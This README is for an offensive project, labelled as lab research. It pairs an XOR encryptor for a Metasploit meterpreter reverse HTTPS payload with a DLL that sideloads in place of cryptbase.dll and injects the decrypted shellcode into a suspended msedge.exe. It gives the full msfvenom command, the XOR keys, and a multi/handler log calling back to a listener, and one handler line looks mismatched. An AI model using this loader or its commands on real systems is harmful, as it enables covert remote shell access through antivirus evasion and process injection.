# XORer / Notepad Shellcode Project

For authorized lab research and education only.

Two source files:

1. `xorrer.cpp` — Linux/C++ XOR encryptor/decryptor (compiled with `g++`).
2. `notepadinject.cpp` — Windows DLL that injects a (XOR-decrypted) shellcode into a suspended `msedge.exe` process.

## Build (Linux / xorrer.cpp)

```
g++ xorrer.cpp -o XORer
```

Run it:

```
./XORer <input_file> <xor_key> <output_file>
```

## Metasploit payload (first code)

Generate a raw reverse HTTPS payload:

```
msfvenom -p windows/x64/meterpreter_reverse_https LHOST=10.10.14.58 LPORT=443 -f raw -o https_raw
```

XOR-encrypt the payload (key: `UVNWCVDSDSFEEFDSFSF`):

```
./XORer https_raw UVNWCVDSDSFEEFDSFSF https_enc
```

XOR is symmetric: decrypting is the same operation with the key as the "input":

```
./XORer https_enc UVNWCVDSDSFEEFDSFSF decrypted_raw
```

## Windows DLL (notepadinject.cpp)

`notepadinject.cpp` is Windows-only and must be compiled with Visual Studio (MSVC):

- It references `windows.h`, `winternl.h`, and a custom resource `resource.h` (`IDR_SHELL1`, name `SHELL`).
- It exports `SystemFunction001..005`, `SystemFunction028..029`, `SystemFunction034`, `SystemFunction036`, `SystemFunction040..041` from `System32\cryptbase.dll`.
- The embedded shellcode is stored in a resource and decrypted in memory with the key `"Uoajs2@ahiushidasd"`.
- On `DLL_PROCESS_ATTACH` it creates `msedge.exe` suspended, allocates memory in that process, writes the decrypted shellcode, and creates a remote thread to execute it.

## Metasploit handler (SSL)

```
msf exploit(multi/handler) > set LHOST 192.168.2.129
LHOST => 192.168.2.129
msf exploit(multi/handler) > set LPORT 443
LPORT => 443
msf exploit(multi/handler) > set HandlerSSLCert /home/pebble/.msf4/loot/20260618121124_default_150.171.22.12_150.171.22.12_pe_527915.pem
HandlerSSLCert => /home/pebble/.msf4/loot/20260618121124_default_150.171.22.12_150.171.22.12_pe_527915.pem
msf exploit(multi/handler) > set StagerVerifySSLCert true
exitonsession => false
msf exploit(multi/handler) > run
[*] Started HTTPS reverse handler on https://192.168.2.129:443
```

(Option spelling: `set StagerVerifySSLCert true` — not `stagerVerifySSLCert`.)

## Screenshots

![XORer usage](screenshot.png)
